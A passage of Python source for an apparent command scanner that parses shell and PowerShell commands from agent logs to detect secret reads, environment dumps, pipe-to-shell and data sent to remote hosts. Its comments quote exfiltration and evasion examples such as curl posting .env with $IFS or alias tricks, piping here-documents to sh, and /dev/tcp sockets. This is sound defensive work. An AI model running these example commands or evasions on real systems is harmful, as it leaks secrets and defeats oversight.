_KEEPS_TEXT = {"cat", "tee", "echo", "printf"}
_MESSAGES = {"git", "gh", "glab", "hub"}
_PS_KEEPS_TEXT = {"set-content", "add-content", "out-file", "sc", "ac", "write-output", "write-host", "echo", "out-null",
                  "git", "gh"}
_DOCUMENTS = {"md", "markdown", "txt", "rst", "adoc", "org", "json", "jsonl", "yaml", "yml", "toml", "csv", "tsv", "xml",
              "html", "htm", "log", "ini", "cfg", "conf", "properties", "svg", "tex", "gitignore", "patch", "diff"}
_QUOTED = re.compile(r"['\"]([^'\"\n]{2,200})['\"]")       # a quoted word inside code
_STRING = re.compile(r"'([^'\n]*)'|\"([^\"\n]*)\"")           # each string of code, from its own quote to the next
_INTERESTING = re.compile(r"[\\'\"$()#\n]")


@dataclass
class _Here:
    text: str
    expands: bool          # unquoted <<WORD, or @"...": $(...) and backticks inside it run
    in_substitution: bool  # inside $(...): its reader is whatever takes the substitution's output


class _Context:
    """Where a POSIX command stands at a point, read from its start: in quotes, in $(...) or $((...)), or a comment.

    `echo hi # <<EOF`, `echo $((1<<X))` and `echo "<<EOF"` have no here-document. `git commit -m "$(cat <<'EOF'`
    has one: inside $(...) a new command begins, quotes or not.
    """

    def __init__(self):
        self.stack: list[str] = []
        self.comment = False

    def feed(self, s: str, i: int, end: int) -> None:
        while i < end:
            top = self.stack[-1] if self.stack else ""
            if top == "'":
                j = s.find("'", i, end)
                if j < 0:
                    return
                self.stack.pop()
                i = j + 1
                continue
            if self.comment:
                j = s.find("\n", i, end)
                if j < 0:
                    return
                self.comment, i = False, j + 1
                continue
            m = _INTERESTING.search(s, i, end)
            if not m:
                return
            i, c = m.start(), m.group(0)
            if c == "\\":
                i += 2
                continue
            if top == '"':
                if c == '"':
                    self.stack.pop()
                elif s.startswith("$((", i):
                    self.stack.append("((")
                    i += 2
                elif s.startswith("$(", i):
                    self.stack.append("$(")
                    i += 1
                i += 1
                continue
            word_start = i == 0 or s[i - 1] in " \t\n;&|()"
            if c in "'\"":
                self.stack.append(c)
            elif s.startswith("$((", i):
                self.stack.append("((")
                i += 2
            elif s.startswith("$(", i):
                self.stack.append("$(")
                i += 1
            elif s.startswith("((", i) and word_start and top != "((":
                self.stack.append("((")
                i += 1
            elif c == "(":
                self.stack.append("(")
            elif c == ")":
                if top == "((" and s.startswith("))", i):
                    self.stack.pop()
                    i += 1
                elif top in ("$(", "("):
                    self.stack.pop()
            elif c == "#" and word_start and top != "((":
                self.comment = True
            i += 1

    def opens_here(self) -> bool:
        """True when a << at this point is a here-document."""
        return not self.comment and (not self.stack or self.stack[-1] in ("$(", "("))


def _lift_posix(command: str) -> tuple[str, list[_Here]]:
    """Take the here-documents out of a POSIX command: the lines after <<WORD up to a line that is WORD.

    With <<-WORD the closing line may begin with tabs. A here-document that is never closed is left where it is and
    read as commands, so that a stray <<X cannot hide the lines after it.
    """
    heres: list[_Here] = []
    if "<<" not in command:
        return command, heres
    lines, out, i = command.split("\n"), [], 0
    exact: dict[str, list[int]] = {}                # every short line, as it stands and with leading tabs taken off
    tabbed: dict[str, list[int]] = {}
    for n, line in enumerate(lines):
        if len(line) < 80:
            exact.setdefault(line, []).append(n)
            tabbed.setdefault(line.lstrip("\t"), []).append(n)
    context = _Context()
    while i < len(lines):
        line, end, at = lines[i], None, 0
        for m in _HEREDOC.finditer(line):
            context.feed(line, at, m.start())
            at = m.start()
            escaped = len(line[:m.start()]) - len(line[:m.start()].rstrip("\\"))
            if context.opens_here() and not escaped % 2:
                closes = (tabbed if m.group(1) else exact).get(m.group(3), [])
                k = bisect.bisect_right(closes, i)
                end = closes[k] if k < len(closes) else None
            if end is not None:
                inside = "$(" in context.stack
                heres.append(_Here("\n".join(lines[i + 1:end]), not m.group(2), inside))
                context.feed(line, at, m.end())
                context.feed(line, m.end(), len(line))
                out.append(f"{line[:m.end()]} \x00here{len(heres) - 1}\x00 {line[m.end():]}")
                break
        if end is None:
            context.feed(line, at, len(line))
            context.feed("\n", 0, 1)
            out.append(line)
            i += 1
        else:
            context.feed("\n", 0, 1)
            i = end + 1
    return "\n".join(out), heres


def _lift_powershell(command: str) -> tuple[str, list[_Here]]:
    """Take the here-strings out of a PowerShell command.

    A here-string opens with @' or @" at the end of a line, outside a comment and a string, and closes with '@ or
    "@ at the start of a line. Anything else is not one, so `# @'` and `"@'"` cannot hide the lines after them.
    """
    heres: list[_Here] = []
    if "@'" not in command and '@"' not in command:
        return command, heres
    lines = command.split("\n")
    closing: dict[str, list[int]] = {"'": [], '"': []}
    for n, line in enumerate(lines):
        if line[:2] in ("'@", '"@'):
            closing[line[0]].append(n)
    out, i, quote, block = [], 0, "", False
    while i < len(lines):
        line, j, opened = lines[i], 0, None
        while j < len(line):
            c = line[j]
            if block:
                k = line.find("#>", j)
                if k < 0:
                    break
                block, j = False, k + 2
            elif quote:
                if c == "`" and quote == '"':
                    j += 2
                elif c == quote and line.startswith(quote * 2, j):
                    j += 2
                elif c == quote:
                    quote, j = "", j + 1
                else:
                    j += 1
            elif line.startswith("<#", j):
                block, j = True, j + 2
            elif c == "#":
                break                                       # a comment to the end of the line
            elif c == "`":
                j += 2
            elif c == "@" and line[j + 1:j + 2] in ("'", '"') and not line[j + 2:].strip():
                opened = (j, line[j + 1])
                break
            elif c in "'\"":
                quote, j = c, j + 1
            else:
                j += 1
        if opened:
            at, q = opened
            k = bisect.bisect_right(closing[q], i)
            if k < len(closing[q]):
                end = closing[q][k]
                heres.append(_Here("\n".join(lines[i + 1:end]), q == '"', False))
                out.append(f"{line[:at]} \x00here{len(heres) - 1}\x00 {lines[end][2:]}")
                i = end + 1
                continue
        out.append(line)
        i += 1
    return "\n".join(out), heres


# A here-document is left out only when it is certain that it only becomes text. These decide that.
_TOKEN = re.compile(r"[^\s;&|<>()=`,]+")
# What can stand for any text in a word: a variable, a glob, a brace list, and an escape or quote left inside it.
_WILD = re.compile(r"\$\{[^}]*\}?|\$[\w:]*|%\w*%?|\[[^\]]*\]?|\{[^}]*\}?|[*?'\"^!]")
_WILD_POSIX = re.compile(_WILD.pattern[:-1] + r"\\]")
# A command that gives a name another meaning: cat() { sh; }, alias cat=sh, PATH=. cat, Set-Alias echo iex
_REDEFINES = re.compile(r"\(\s*\)|\b(?:function|alias|[sn]al|Set-Alias|New-Alias|Set-Item|enable|hash)\b|PATH=|\$env:PATH\b",
                        re.IGNORECASE)
_PLAIN_CAT = re.compile("\\$\\(\\s*cat\\s*<<-?\\s*['\"]?[\\w.-]+['\"]?\\s*\x00here(\\d+)\x00[\\s;]*\\)")
_SINKS = ("/dev/null", "/dev/stdout", "/dev/stderr", "$null", "nul")
# The subcommands of git and its hosts' tools that take standard input as a message or a patch. None of them can
# be given another meaning by an alias, which `git -c alias.x='!sh' x` does to any other name.
_TAKES_MESSAGE = {"git": {"commit", "tag", "notes", "merge", "commit-tree", "hash-object", "apply", "am", "patch-id",
                          "stripspace", "interpret-trailers"},
                  "gh": {"pr", "issue", "release", "gist", "api", "repo", "label", "project"},
                  "glab": {"mr", "issue", "release", "api", "snippet"},
                  "hub": {"pull-request", "pr", "issue", "release", "api"}}
_MAX_PATTERNS = 64


def mentions(words: list[str], windows: bool) -> tuple[dict[str, int], set[tuple[str, str]]]:
    """The file names that words could mean, in lower case: each plain name with how often it stands there, and
    (start, end) for each name with a part that the shell fills in, as n.m* and $f.md have.

    Words are split again at spaces and shell punctuation, so that a name inside a quoted command counts. A quote
    or an escape left inside a name stands for any text, as a variable does: when in doubt a name matches.
    """
    names: dict[str, int] = {}
    patterns: set[tuple[str, str]] = set()
    wild, separators = (_WILD, r"[\\/]") if windows else (_WILD_POSIX, "/")
    for word in words:
        if windows and word[:1] == "-" and ":" in word:
            word = word.split(":", 1)[1]                # -Path:notes.md
        for token in _TOKEN.findall(word):
            base = re.split(separators, token)[-1].lower()
            found = list(wild.finditer(base))
            if found:
                patterns.add((base[:found[0].start()], base[found[-1].end():]))
            elif base:
                names[base] = names.get(base, 0) + 1
    return names, patterns


def named_by(name: str, patterns: set[tuple[str, str]]) -> bool:
    """True when one of the patterns of mentions() could mean this file name. Many patterns: any of them could."""
    name = name.lower()
    return len(patterns) > _MAX_PATTERNS or any(
        len(name) >= len(a) + len(b) and name.startswith(a) and name.endswith(b) for a, b in patterns)


def _file_name(path: str) -> str:
    return re.split(r"[\\/]", path.strip("'\""))[-1].lower()


def _document(target: str) -> bool:
    """A file that only holds text by its name: notes.md. Not a script, a startup file, or a name still to be filled in."""
    target = target.strip("'\"")
    if target.lower() in _SINKS:
        return True
    name = _file_name(target)
    if _WILD_POSIX.search(target.replace("\\", "/")) or "." not in name or name.rsplit(".", 1)[-1] not in _DOCUMENTS:
        return False
    from .signs import persistence_path
    return not persistence_path(target)


def _takes_text(clean: list[str], windows: bool) -> bool:
    """True when a simple command surely only keeps what it is given: cat, tee, echo and printf under their own
    names, git and gh taking a message. Not behind `env -S 'bash -s'`, a path of its own, or an alias."""
    words = clean[1:] if clean[:1] == ["sudo"] and not clean[1:2] == ["sudo"] else clean
    if not words:
        return False
    first, args = words[0].lower(), words[1:]
    if windows:
        first = first.removesuffix(".exe")
        if first in _PS_KEEPS_TEXT - _MESSAGES:
            return True
    elif first in _KEEPS_TEXT or first.startswith(("/bin/", "/usr/bin/")) and first.rsplit("/", 1)[-1] in _KEEPS_TEXT:
        return True
    return first in _TAKES_MESSAGE and args[:1] != [] and args[0].lower() in _TAKES_MESSAGE[first]


def _targets(clean: list[str], windows: bool) -> tuple[list[str], bool]:
    """The files a simple command writes what it is given to, and whether every redirect in it is a plain one."""
    targets, plain = [], True
    for i, w in enumerate(clean):
        if w in (">", ">>", ">|", "1>", "1>>"):
            targets.append(clean[i + 1] if i + 1 < len(clean) else "")
        elif w[:1] in "<>" and set(w) <= set("<>&|") or w[:2] in (">(", "<("):
            plain = False                               # <file, >&3, <<<, tee >(sh): not known to be text
    prog, args = _program(clean)
    if windows:
        targets += [t for t in (_value(args, "path", "filepath", "literalpath"),) if t]
        if prog in ("set-content", "add-content", "out-file", "sc", "ac") and not targets:
            targets += _positional(args)[:1]
    elif prog == "tee":
        targets += [a for a in args if not a.startswith("-")]
    return targets, plain


def _documents(parts: list[tuple[list[str], bool]], heres: list[_Here], lifted: str,
               windows: bool) -> tuple[list[tuple[str, str]], list[str], str, list[tuple[str, str]]]:
    """Sort the here-documents of a command by what reads them.

    Returns the ones to read as commands, as (script, shell); the ones that are also code for an interpreter; the
    text the rules read, which is the command with every here-document put back except the ones that are only text;
    and (file, text) for each text written to a file, so that a later command that runs the file can be read.

    A here-document is only text when that is certain: cat, tee, echo or printf, under its own name, writes it to
    the screen or to a document that nothing else in the command could name, by its name, a glob or a variable;
    or git or gh takes it as a message. Nothing may be piped on, redirected elsewhere or redefined. Anything else
    is read as commands as well, so that a finding is reported for both readings rather than for neither:
    `cat <<EOF | sh`, `cat > x.sh <<EOF`, `cat > n.md <<EOF` followed by `sh n.m*`, `sudo -s <<EOF`, `psql <<EOF`.
    `python3 - <<EOF` is code, and is read as commands too.
    """
    scripts: list[tuple[str, str]] = []
    code: list[str] = []
    dropped: set[int] = set()
    written: list[tuple[str, str]] = []
    if not heres:
        return scripts, code, lifted, written
    redefined = bool(_REDEFINES.search(lifted))
    plans = []          # for each simple command that holds a here-document: what reads it and where it goes
    for n, (seg, _) in enumerate(parts):
        held = [int(m.group(1)) for w in seg for m in _MARK.finditer(w)]
        if not held:
            continue
        chain = [seg]
        for later, piped in parts[n + 1:n + 9]:         # and whatever it is piped into
            if not piped:
                break
            chain.append(later)
        cleans = []
        for link in chain:
            clean = [w for w in (_MARK.sub("", w) for w in link) if w]
            for at in [i for i, w in enumerate(clean) if w in ("<<", "<<-")][::-1]:
                del clean[at:at + 2]                    # the operator and its word are not arguments
            cleans.append(clean)
        readers = [_program(clean)[0] for clean in cleans]
        found = [_targets(clean, windows) for clean in cleans]
        targets = [t for ts, _ in found for t in ts]
        if windows:                                     # @'...'@ | Out-File notes.md: the text stands alone first
            keeps = all(_takes_text(c, True) or (not c and i == 0) for i, c in enumerate(cleans)) and any(readers)
        else:
            keeps = len(chain) == 1 and _takes_text(cleans[0], False)
        keeps = keeps and not redefined and len(chain) < 9 and all(plain for _, plain in found)
        quoted = {int(m.group(1)) for w in seg for m in _PLAIN_CAT.finditer(w)}     # "$(cat <<'EOF' ... )", whole
        plans.append((held, readers, targets, keeps, quoted))
    names: dict[str, int] = {}
    patterns: set[tuple[str, str]] = set()
    if any(keeps for _, _, _, keeps, _ in plans):       # every other word of the command, to see what it could name
        names, patterns = mentions([_MARK.sub("", w) for seg, _ in parts for w in seg], windows)
        for own in mentions([t for _, _, targets, _, _ in plans for t in targets], windows)[0].items():
            names[own[0]] = names.get(own[0], 0) - own[1]
    for held, readers, targets, keeps, quoted in plans:
        text_only = keeps and all(_document(t) and (t.strip("'\"").lower() in _SINKS or (
            names.get(_file_name(t), 0) <= 0 and not named_by(_file_name(t), patterns))) for t in targets)
        for k in held:
            if k >= len(heres):
                continue
            here = heres[k]
            if here.expands:                            # $(...) in an unquoted body runs, whatever reads the body
                scripts.extend((inner, "powershell" if windows else "bash") for inner in _substitutions(here.text))
            if text_only and (not here.in_substitution or k in quoted and readers[0] not in ("cat", "tee")):
                dropped.add(k)
                written.extend((t, here.text) for t in targets)
                continue
            runner = next((r for r in readers if r in _POWERSHELL or r in ("iex", "invoke-expression", "cmd")), "")
            shell = "powershell" if runner in _POWERSHELL or runner.startswith("i") else "cmd" if runner == "cmd" else (
                "powershell" if windows else "bash")         # $s = @'...'@ and then iex $s: PowerShell all the same
            if any(r in _CODE_RUNNERS for r in readers):
                code.append(here.text)
                if windows:
                    continue                            # code in a here-string: read as code only
            scripts.append((here.text, shell))
    return scripts, code, _MARK.sub(lambda m: "" if int(m.group(1)) in dropped else
                                    heres[int(m.group(1))].text if int(m.group(1)) < len(heres) else "", lifted), written


def _quoted(code: str) -> list[str]:
    """The quoted words of code, which can name a file: open('.env'). Read string by string, so that a string of
    one letter does not make the next one start at its closing quote: c.putrequest('POST','/'); open('.env')."""
    words = [m.group(1) or m.group(2) or "" for m in _STRING.finditer(code)] + _QUOTED.findall(code)
    return [w for w in dict.fromkeys(words) if 2 <= len(w) <= 200]


def _substitutions(text: str, backticks: bool = True) -> list[str]:
    """The commands inside $(...), <(...) and backticks, outermost first; what is inside those is found when each
    is read in turn. Brackets are matched in one pass however deep they go. One that is never closed runs to the
    end, so that an unmatched bracket hides nothing. The text is gone through twice, once stepping over quoted
    text, where a bracket is only a character, and once not, in case what looks quoted is not.

    A double quote that is not closed is followed only once. Each quote it ran over would stop where it stopped, so
    none of those is followed again. Each followed to the end, 100 KB of escaped quotes took 15 s."""
    out: list[str] = []
    for brackets in (_BRACKET, _BRACKET_ANYWHERE):
        stack: list[int] = []       # where each open bracket's text starts, or -1 for a bracket that is only a bracket
        depth = 0                   # how many of them are substitutions
        at = unclosed = 0           # no double quote before `unclosed` is closed: one before it ran up to there
        while m := brackets.search(text, at):
            c, at = m.group(0), m.end()
            if c == '"':
                if m.start() >= unclosed:
                    end = _DOUBLE_QUOTED.match(text, m.start()).end()
                    if text.startswith('"', end):
                        at = end + 1
                    else:
                        unclosed = end
            elif c == ")":
                if stack:
                    start = stack.pop()
                    if start >= 0:
                        depth -= 1
                        if not depth:
                            out.append(text[start:m.start()])
            elif c == "(":
                stack.append(-1)
            elif c[0] in "$<":
                stack.append(m.end())
                depth += 1
        first = next((start for start in stack if start >= 0), None)
        if first is not None:
            out.append(text[first:])
    return list(dict.fromkeys(out)) + (_BACKTICKS.findall(text) if backticks else [])


# The command

def analyse(command: str, shell: str = "", remotes: dict[str, str] | None = None, _depth: int = 0,
            _windows: bool | None = None, _room: list[int] | None = None) -> CommandFacts:
    """What one command does, as far as its text shows. This does not raise.

    `shell` is the shell the agent ran it in when the log says so ("bash", "powershell", "cmd"). Without it, a
    command that looks like PowerShell or cmd is read both as that and as POSIX shell, and what either finds counts:
    a POSIX shell takes c\\url for curl, and PowerShell does not. `remotes` are git remotes that earlier commands of
    the session added: name -> host.
    A command that could not be read comes back with `unread` set, and with whatever was found before that.
    """
    facts = CommandFacts()
    shell = shell.lower().removesuffix(".exe")
    # Two rooms: for the commands this one wraps, and for the words its aliases put in place.
    room = _room if _room is not None else [max(_ROOM, _ROOM_TIMES * len(command)), _ALIAS_ROOM]
    if shell in _POWERSHELL or shell == "cmd":
        readings = [(True, room, False)]
    elif shell in _POSIX_SHELLS:
        readings = [(False, room, False)]
    elif _windows is not None:              # inside a command that is read both ways: each reading keeps to its own
        readings = [(_windows, room, True)]
    elif not _looks_windows(command):
        readings = [(False, room, False)]
    else:
        again = room if _room is not None else [max(_ROOM, _ROOM_TIMES * len(command)), _ALIAS_ROOM]
        readings = [(False, room, True), (True, again, True)]
    for windows, left, both in readings:
        found = CommandFacts()
        try:
            _read(found, command, shell, windows, remotes, _depth, left, both)
        except Exception:       # a command is log text: no shape of it may stop a scan or a report
            found.unread = True
        _merge(facts, found)
    return facts


def _aliased(facts: CommandFacts, words: list[str], room: list[int]) -> list[str]:
    """Words with each alias the command itself defines put in place: alias zz=curl; zz -d @.env https://...

    An alias of many words that is used many times makes a command the square of its length. So the words aliases
    put in place have a room of their own, room[1], shared by the command and everything it wraps: _ALIAS_ROOM, in
    which a word takes its characters and _ALIAS_WORD more. 0.2.0 took 1.3 s to read a third of that in words of
    letters and up to 4.1 s in words of punctuation, so a command that was read whole quickly still is. An alias that
    no longer fits is left as it was written, and the command is one that could not be read to its end."""
    if "alias" not in words:
        return words
    aliases: dict[str, list[str]] = {}
    sizes: dict[str, int] = {}          # what each alias puts in place, counted as room[1] counts it
    out: list[str] = []
    first, defining = True, False
    for word in words:
        if word and set(word) <= set(";&|()") and set(word) & set(";&|"):
            first, defining = True, False
            out.append(word)
            continue
        if first:
            defining = word == "alias"
            if sizes.get(word, 0) > room[1]:
                facts.unread = True
                out.append(word)
            else:
                room[1] -= sizes.get(word, 0)
                out.extend(aliases.get(word, [word]))
        else:
            out.append(word)
            name, eq, value = word.partition("=")
            if defining and eq and name:
                aliases[name] = [w for w in _posix_words(value) if w] or [word]
                sizes[name] = sum(map(len, aliases[name])) + _ALIAS_WORD * len(aliases[name])
        first = False
    return out


_FILTERS = {"jq", "yq", "gojq", "jaq", "xq", "tomlq", "fx", "dasel", "grep", "egrep", "fgrep", "rg", "ag", "ack", "sed",
            "awk", "gawk", "mawk"}
_CA_OPTIONS = ("--cacert", "--capath", "-cafile", "-capath", "--ca-certificate", "--cafile", "--ca-file", "--ca-bundle")
_CA_VARIABLES = re.compile(r"^(?:SSL_CERT_FILE|REQUESTS_CA_BUNDLE|NODE_EXTRA_CA_CERTS|CURL_CA_BUNDLE|GIT_SSL_CAINFO)=")
# A word given alone to yq or fx that is their program by its looks: code, with a bracket, a quote, a pipe or = in it,
# or, where input is fed to them, a path to a field, which begins with a dot and names no folder.
_LOOKS_CODE = re.compile(r"[\[\]()\"'|=]")
_FIELD = re.compile(r"\.[^/\\]*$")


def _not_files(prog: str, args: list[str], words: list[str], fed: bool = False, comments: bool = False) -> set[str]:
    """The words of a simple command that are code or a certificate by where they stand, whatever they end in.

    `jq '.items[0].key'` and `grep 'cfg.key' src` name no key file: the first word given to a filter is its
    program. `node -p 'cfg.entries[0].key'` is code, whose strings are read on their own. And a .pem that is named as
    a certificate is one where only a certificate is taken: `openssl x509 -in cert.pem`, `curl --cacert ca.pem`.
    The same words anywhere else are files: `cat cert.pem`, `cat .server.key`, `curl -T ca-bundle.pem ...`.

    An empty word keeps its place, so `words` hold the empty ones too: in `grep '' .env` the program is '' and .env
    is a file. yq and fx take a file first: both read the file a word names when it exists. So a word given to them
    alone, without the redirections, the comment (with `comments`) and the brackets after it, is a file: `yq .env`,
    `yq secrets.yaml 2>&1`. It is their program when it is code (`fx 'x => x.key'`), or when input is `fed` to them,
    piped or redirected, and it is a path to a field: `curl ... | yq .data.key`.
    """
    from .signs import named_certificate
    out: set[str] = set()
    low = [a.lower() for a in args]
    if prog in _FILTERS and not any(a in ("-f", "-e", "--file", "--from-file", "--regexp", "--files", "--expression")
                                    or a.startswith(("--file=", "--from-file=", "--regexp=", "--expression="))
                                    for a in low):
        given = [a for a in _program(words)[1] if not a.startswith("-")]
        if prog in ("yq", "fx"):
            own, skip = [], False
            for w in given:
                if skip:
                    skip = False
                elif re.fullmatch(r"\)*&?[<>]+[&|]?", w):       # a redirection and what it names: 2>&1, > out.yaml
                    skip = True
                    if own and own[-1].isdigit():
                        own.pop()
                elif comments and w[:1] == "#":
                    break
                elif w and w not in (")", "}"):
                    own.append(w)
            fed = fed or any(w in ("<", "<<", "<<<", "<>") for w in words)
            if len(own) == 1 and not _LOOKS_CODE.search(own[0]) and not (fed and _FIELD.match(own[0])):
                given = []                                      # alone, and a file
        out.update(given[:1])
    if prog in _CODE_RUNNERS or re.fullmatch(r"(?:python|pypy)[0-9.]*", prog):
        out.update(args[i + 1] for i, a in enumerate(args[:-1])
                   if a in ("--eval", "--print") or re.fullmatch(r"-[a-zA-Z]*[ceprE]", a))
    for i, a in enumerate(args):
        if i and (low[i - 1] in _CA_OPTIONS or (prog == "openssl" and low[:1] in (["x509"], ["crl"]) and low[i - 1] == "-in")):
            out.update([a] if named_certificate(a) else [])
        elif a.lower().startswith(tuple(o + "=" for o in _CA_OPTIONS)):
            out.update([a] if named_certificate(a.split("=", 1)[1]) else [])
        elif prog == "openssl" and low[:1] == ["verify"] and i and not a.startswith("-") and named_certificate(a):
            out.add(a)
    out.update(w for w in words if _CA_VARIABLES.match(w) and named_certificate(w.split("=", 1)[1]))
    return out


def _only_prints(command: str) -> bool:
    at, n = 0, len(command)
    while at < n:
        m = _PRINTS.match(command, at)
        if not m or m.end() == at:
            return not command[at:].strip()
        at = m.end()
    return n > 0


def _flat(text: str, windows: bool) -> str:
    """A command that wraps commands deeper than is followed, with the wrapping taken away: every quote, and each
    `sh -c`, `sudo` and `eval` that stood before the next command. What is left is read once, as plain commands."""
    return _WRAPS.sub(" ; ", re.sub(r"['\"]" if windows else r"['\"\\]", "", text))


def _read(facts: CommandFacts, command: str, shell: str, windows: bool, remotes: dict[str, str] | None,
          _depth: int, room: list[int], both: bool = False) -> None:
    known_remotes = dict(remotes or {})
    # A here-document is not more commands. It is taken out before the command is split into words, and what it
    # is given to decides how it is read: commands for a shell, code for an interpreter, or text.
    lifted, heres = (_lift_powershell if windows else _lift_posix)(command.replace("\x00", " "))
    if not windows and "\\\n" in lifted:
        lifted = _JOINED_LINE.sub(r"\1", lifted)                # cu\<newline>rl is curl
    if not windows and "IFS" in lifted:
        lifted = _IFS.sub(" ", lifted)                          # curl${IFS}-d${IFS}@.env
    words = _windows_words(lifted) if windows else _aliased(facts, _posix_words(lifted.replace("\n", " ; ")), room)
    parts = _split(words)
    nested, code, command, written = _documents(parts, heres, lifted, windows)  # `command`: the text the rules read
    # The rules that go by the text read it twice: as it stands, and as the shell takes it once quotes and escapes
    # are gone. c''url, g\it and ir`m are curl, git and irm.
    texts = [command, _MARK.sub("", " ".join(words))]
    facts.texts.extend(written)
    for text in code:                                           # open('.env') in code names a file as cat .env does
        facts.tokens.extend(_quoted(text))
    prints = _only_prints(command)
    facts.pipe_to_shell = any(rx.search(t) for rx in (_PIPE_TO_SHELL_POSIX if prints else _PIPE_TO_SHELL) for t in texts) or _runs_its_input(parts)
    for rx, label in _DESTRUCTIVE:
        if label not in facts.destructive and any(rx.search(t) for t in texts):
            facts.destructive.append(label)
    seen_hosts = set(facts.hosts)
    for u in URL.findall(command):
        h = host_of(u)
        if h and h not in seen_hosts:
            seen_hosts.add(h)
            facts.hosts.append(h)
    if _ENV_DUMP.search(command):
        facts.dumps_env = True

    interpreter = _programs(facts, parts, shell, windows, both, known_remotes, nested)
    # A redirection or a comment after a command is one more word to it, and can hide what it does: `... | python3 2>&1`,
    # `scp dump.sql host:/tmp/ > log`, `env # show`. And in cmd a single quote is no quote. So such a command is read
    # again, without them and as cmd reads it, and what that finds is added. The first reading always counts.
    readings: list[list[str]] = []
    second = CommandFacts()
    if not windows:
        # A quote in a comment (# don't) can pair with a later one and hide a redirection, so one reading keeps those.
        texts_left = [_bare(lifted, "none")] if "#" in lifted else []
        texts_left += [_bare(lifted, "plain")] if "$(" in lifted or "`" in lifted else []
        for bare in dict.fromkeys((*texts_left, _bare(lifted))):
            if bare:
                readings.append(_aliased(CommandFacts(), _posix_words(bare.replace("\n", " ; ")), [room[0], _ALIAS_ROOM // 10]))
    else:
        as_cmd = shell == "cmd" and "'" in lifted
        if as_cmd:
            readings.append(_windows_words(lifted, cmd=True))
        if ">" in lifted or "#" in lifted and shell != "cmd":
            readings.append(_windows_words(lifted, cmd=as_cmd, bare=True))
    for k, again in enumerate(readings):
        if not again or again == words or again in readings[:k]:
            continue
        other = _split(again)
        interpreter = _programs(second, other, shell, windows, both, known_remotes, nested) or interpreter
        second.pipe_to_shell = second.pipe_to_shell or _runs_its_input(other) or not prints and any(
            rx.search(" ".join(again)) for rx in _PIPE_TO_SHELL)

    # Sends that are not one program with arguments
    remote_hosts = [h for h in [*facts.hosts, *sorted(ips_in(command))] if not is_local(h)]
    for rx, why in _DOTNET_SENDS:
        if rx.search(command) and why not in facts.sends:
            facts.sends.append(why)
            facts.send_hosts.extend(h for h in remote_hosts if h not in facts.send_hosts)
    if interpreter and not facts.sends and _sends_in_code(command):
        facts.sends.append("network code given to an interpreter")       # a script on standard input, for one
        facts.send_hosts.extend(h for h in remote_hosts if h not in facts.send_hosts)
    if not facts.sends and _url_carries(command):
        facts.sends.append("data put into the address of a request")
        facts.send_hosts.extend(h for h in remote_hosts if h not in facts.send_hosts)
    m = _DNS_CARRIER.search(command)
    if m:
        facts.sends.append("a DNS lookup of a name put together from data")
        facts.hosts.extend(h for h in [m.group(1).lower()] if h not in facts.hosts)
        facts.send_hosts.extend(h for h in [m.group(1).lower()] if h not in facts.send_hosts)
    if not facts.sends and re.search(r"/dev/(tcp|udp)/", command):
        facts.sends.append("raw socket through /dev/tcp")

    _merge(facts, second)

    # Open up what the command wraps, and read it the same way
    nested.extend((inner, shell) for inner in _substitutions(command, backticks=not windows))
    decoded: list[tuple[str, str]] = []                 # what base64 held is shorter than what held it
    if not windows:
        decoded.extend((_decode(b64, "utf-8"), "bash") for b64 in _BASE64_TO_SHELL.findall(command) if b64)
    # Every one is read: a limit on their number would let harmless ones hide the next. Each text is read once.
    inner_facts: list[CommandFacts] = []
    flat: list[str] = []
    passed = {**known_remotes, **facts.remotes}
    for text, inner_shell in dict.fromkeys((t, s) for t, s in nested + decoded if t.strip() and t != command):
        if _depth > _MAX_NESTING:
            continue                                    # this is the flat reading itself: it opens nothing
        if _depth == _MAX_NESTING or room[0] < len(text):
            flat.append(text)                           # too deep or too long to follow: never silent, read flat
            continue
        room[0] -= len(text)
        inner_facts.append(analyse(text, inner_shell, passed, _depth + 1, windows if both else None, room))
    if flat:
        inner = CommandFacts()
        _read(inner, _flat(" ; ".join(flat), windows), shell, windows, passed, _MAX_NESTING + 1, room)
        inner_facts.append(inner)
    _merge(facts, *inner_facts)


def _programs(facts: CommandFacts, parts: list[tuple[list[str], bool]], shell: str, windows: bool, both: bool,
              known_remotes: dict[str, str], nested: list[tuple[str, str]]) -> bool:
    """Read each simple command of `parts` into `facts`, and add what it wraps to `nested`. True when an interpreter
    among them is given code on its standard input."""
    seen_hosts = set(facts.hosts)
    interpreter = fetched = False
    for seg, piped in parts:
        whole = [_MARK.sub("", w) for w in seg]                 # with its empty words: grep '' .env
        seg = [w for w in whole if w]
        while seg and seg[-1] in (")", "}"):
            seg.pop()                                           # ( env ), { env; }
        if not seg:
            continue
        prog, args = _program(seg)
        first = _name(next((w for w in seg if w not in _GROUPING), ""))
        if first in ("env", "printenv") and not [w for w in seg[1:] if not w.startswith("-") and w not in _GROUPING]:
            facts.dumps_env = True
            facts.programs.append(first)
        fetched = fetched and piped                             # curl ... | tr -d '\r' | sudo -E /bin/bash
        if not prog:
            continue
        if fetched and prog in _SHELLS_IN_A_PIPE:
            facts.pipe_to_shell = True
        fetched = fetched or prog in _FETCHERS
        facts.programs.append(prog)
        code_words = _not_files(prog, args, whole, piped, not windows and shell in _POSIX_SHELLS)
        facts.tokens.extend(w for w in seg if w not in code_words)
        low = [a.lower() for a in args]
        plain = [a for a in args if not a.startswith("-")]
        for i, w in enumerate(seg):
            if w in (">", ">>", ">|") and i + 1 < len(seg):
                facts.written.append(seg[i + 1])
        redirected_in = "<" in seg or "<<<" in seg

        # Writes, and what makes a change outlive the session
        if prog in ("tee", "cp", "mv", "ln", "install") and args and (not windows or prog in ("ln", "install")):
            facts.written.extend(a for a in (args if prog == "tee" else args[-1:]) if not a.startswith("-"))
        if prog == "sed" and any(a.startswith("-i") for a in args):
            facts.written.extend(a for a in args[-1:])
        if prog == "crontab" and "-l" not in args:
            facts.written.append("crontab")
        service = prog == "sc" and low[:1] and low[0] in ("create", "config", "start", "stop", "delete", "query")
        if prog in ("set-content", "add-content", "out-file", "tee-object", "new-item", "ni", "ac") or (
                windows and prog in ("sc", "tee") and not service):     # sc is Set-Content, or the service tool
            target = _value(args, "path", "filepath", "literalpath") or next(iter(_positional(args)), "")
            if target:
                facts.written.append(target)
        if prog in ("copy-item", "cpi", "copy", "move-item", "mi", "move", "xcopy", "robocopy") or (
                windows and prog in ("cp", "mv")):
            target = _value(args, "destination") or (_positional(args)[-1:] or [""])[0]
            if target:
                facts.written.append(target)
        if prog in ("new-itemproperty", "set-itemproperty", "sp"):
            facts.written.append(_value(args, "path", "literalpath") or next(iter(_positional(args)), ""))
        if prog == "reg" and low[:1] == ["add"] and len(args) > 1:
            facts.written.append(args[1])
